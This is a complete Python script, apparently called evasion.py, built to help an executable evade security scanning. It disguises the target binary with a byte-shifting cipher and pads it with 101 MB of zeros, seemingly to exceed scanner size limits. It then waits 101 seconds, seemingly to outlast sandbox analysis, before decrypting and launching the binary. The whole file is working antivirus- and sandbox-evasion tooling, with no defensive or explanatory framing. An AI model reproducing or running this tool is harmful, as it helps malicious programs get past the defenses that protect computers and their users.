import os
import time
import subprocess
import sys
# Configurable variables
SIZE_INCREASE_MB = 101       # Increase in file size after encryption in MB
EVADE_TIME = 101             # Time to wait before executing the binary, in seconds
KEY_INCREMENT = 5            # Incremental value for encryption key
INDEX_INCREMENT = 100001     # Incremental value for encryption based on file index
def encrypt(file_path, size_increase_mb=SIZE_INCREASE_MB, key_increment=KEY_INCREMENT, index_increment=INDEX_INCREMENT):
    """
    Encrypts the file at `file_path` by modifying each byte based on a calculated encryption key.
    """
    # Calculate padding size in bytes
    size_increase = size_increase_mb * 1024 * 1024
    # Check if the file exists
    if not os.path.isfile(file_path):
        raise FileNotFoundError(f"The file '{file_path}' does not exist.")
    with open(file_path, "r+b") as file:
        original_size = os.path.getsize(file_path)
        # Encrypt each byte in the file
        for j in range(original_size):
            byte = file.read(1)
            file.seek(-1, os.SEEK_CUR)  # Move back one byte to overwrite
            encrypted_byte = (byte[0] + key_increment + (j * index_increment) % 256) % 256
            file.write(bytes([encrypted_byte]))  # Write the encrypted byte
        # Append padding to the file
        file.write(b'\x00' * size_increase)
    print(f"File '{file_path}' encrypted and size increased by {size_increase_mb} MB.")
def decrypt(file_path, size_increase_mb=SIZE_INCREASE_MB, key_increment=KEY_INCREMENT, index_increment=INDEX_INCREMENT):
    """
    Decrypts the file at `file_path` by reversing the encryption algorithm.
    """
    # Calculate padding size in bytes
    size_increase = size_increase_mb * 1024 * 1024
    # Check if the file exists
    if not os.path.isfile(file_path):
        raise FileNotFoundError(f"The file '{file_path}' does not exist.")
    with open(file_path, "r+b") as file:
        # calculate the original file size by subtracting padding size
        original_size = os.path.getsize(file_path) - size_increase
        # decrypt each byte in the file
        for j in range(original_size):
            byte = file.read(1)
            file.seek(-1, os.SEEK_CUR)  # Move back one byte to overwrite
            decrypted_byte = (byte[0] - key_increment - (j * index_increment) % 256) % 256
            file.write(bytes([decrypted_byte]))  # Write the decrypted byte
        # truncate the file to remove padding
        file.truncate(original_size)
    print(f"File '{file_path}' decrypted and padding removed.")
def main():
    """
    Main function to handle encryption, timer, and decryption.
    """
    if len(sys.argv) < 2:
        print("Run: python evasion.py <executable.exe>")
        sys.exit(1)
    executable = sys.argv[1]
    try:
        # encrypt the file
        encrypt(executable)
        # evade for a set amount of time
        print(f"Timer started for {EVADE_TIME} seconds.")
        time.sleep(EVADE_TIME)
        print(f"{EVADE_TIME} seconds have passed, proceeding to decrypt and run the binary.")
        # decrypt the file
        decrypt(executable)
        # execute the decrypted binary
        subprocess.run([executable], check=True)
    except FileNotFoundError as e:
        print(e)
    except subprocess.CalledProcessError as e:
        print(f"Error encountered while running the file: {e}")
if __name__ == "__main__":
    main()
